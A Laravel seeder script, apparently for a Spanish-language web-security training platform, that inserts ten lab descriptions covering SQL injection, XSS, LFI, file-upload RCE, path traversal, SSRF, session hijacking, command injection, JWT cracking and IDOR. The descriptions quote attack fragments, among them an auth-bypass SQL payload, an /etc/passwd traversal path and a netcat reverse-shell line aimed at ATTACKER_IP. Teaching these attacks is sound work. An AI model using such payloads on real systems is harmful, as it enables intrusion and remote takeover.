<?php

namespace Database\Seeders;

use Illuminate\Database\Seeder;
use Illuminate\Support\Str;
use App\Models\Simulacion;

class SimulacionesSeeder extends Seeder
{
    public function run(): void
    {
        $simulaciones = [
            [
                'titulo' => 'SQL Injection – Authentication Bypass',
                'slug' => Str::slug('SQL Injection – Authentication Bypass'),
                'descripcion' => 'Simulación de SQLi clásica para evadir login usando payloads como "admin\'--" y extracción de datos mediante UNION SELECT.',
                'categoria' => 'inyeccion',
                'nivel' => 'intermedio',
            ],
            [
                'titulo' => 'Stored XSS – Cookie Theft Attack',
                'slug' => Str::slug('Stored XSS – Cookie Theft Attack'),
                'descripcion' => 'Ataque XSS persistente donde el atacante roba cookies usando document.cookie y un servidor remoto.',
                'categoria' => 'xss',
                'nivel' => 'intermedio',
            ],
            [
                'titulo' => 'Local File Inclusion (LFI) – Log Poisoning',
                'slug' => Str::slug('Local File Inclusion (LFI) – Log Poisoning'),
                'descripcion' => 'Explotación LFI para ejecutar código manipulando logs del servidor /var/log/apache2/access.log.',
                'categoria' => 'lfi',
                'nivel' => 'avanzado',
            ],
            [
                'titulo' => 'Remote Code Execution – File Upload Bypass',
                'slug' => Str::slug('Remote Code Execution – File Upload Bypass'),
                'descripcion' => 'Carga de archivos maliciosos burlando filtros MIME para ejecutar código (RCE) mediante shells PHP.',
                'categoria' => 'rce',
                'nivel' => 'avanzado',
            ],
            [
                'titulo' => 'Directory Traversal – Sensitive File Extraction',
                'slug' => Str::slug('Directory Traversal – Sensitive File Extraction'),
                'descripcion' => 'Explota rutas como ../../../../etc/passwd para leer archivos internos del servidor.',
                'categoria' => 'traversal',
                'nivel' => 'básico',
            ],
            [
                'titulo' => 'Server Side Request Forgery (SSRF) – Internal Port Scan',
                'slug' => Str::slug('Server Side Request Forgery (SSRF) – Internal Port Scan'),
                'descripcion' => 'Ataque SSRF que permite hacer port scanning interno o acceso a metadatos mediante http://127.0.0.1.',
                'categoria' => 'ssrf',
                'nivel' => 'avanzado',
            ],
            [
                'titulo' => 'Broken Authentication – Session Hijacking Lab',
                'slug' => Str::slug('Broken Authentication – Session Hijacking Lab'),
                'descripcion' => 'Secuestro de sesiones mediante manipulación de cookies, fixation o ID predictibles.',
                'categoria' => 'auth',
                'nivel' => 'intermedio',
            ],
            [
                'titulo' => 'Command Injection – Reverse Shell Payloads',
                'slug' => Str::slug('Command Injection – Reverse Shell Payloads'),
                'descripcion' => 'Inyección de comandos con payloads como ; nc -e /bin/bash ATTACKER_IP 4444.',
                'categoria' => 'cmd_injection',
                'nivel' => 'avanzado',
            ],
            [
                'titulo' => 'JWT Cracking – Weak Secret Key',
                'slug' => Str::slug('JWT Cracking – Weak Secret Key'),
                'descripcion' => 'Ataque basado en descifrar JWT usando rockyou.txt por claves débiles como "password".',
                'categoria' => 'jwt',
                'nivel' => 'intermedio',
            ],
            [
                'titulo' => 'IDOR – Broken Access Control',
                'slug' => Str::slug('IDOR – Broken Access Control'),
                'descripcion' => 'Explotación de fallos de control de acceso modificando IDs de recursos como /user/5/edit.',
                'categoria' => 'idor',
                'nivel' => 'básico',
            ],
        ];

        foreach ($simulaciones as $data) {
            Simulacion::create($data);
        }
    }
}